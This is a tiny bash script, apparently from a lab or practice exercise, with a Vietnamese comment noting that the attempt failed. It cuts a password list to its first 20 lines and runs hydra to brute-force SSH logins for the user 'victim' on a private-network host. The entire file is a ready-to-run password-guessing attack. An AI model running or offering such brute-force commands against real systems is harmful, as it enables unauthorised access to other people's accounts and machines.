#!/bin/bash
# R201 — 20 dòng đầu, thất bại
head -20 ~/pass.txt > /tmp/pass_r6.txt
hydra -l victim -P /tmp/pass_r6.txt -t 4 -s 22 ssh://192.168.56.20
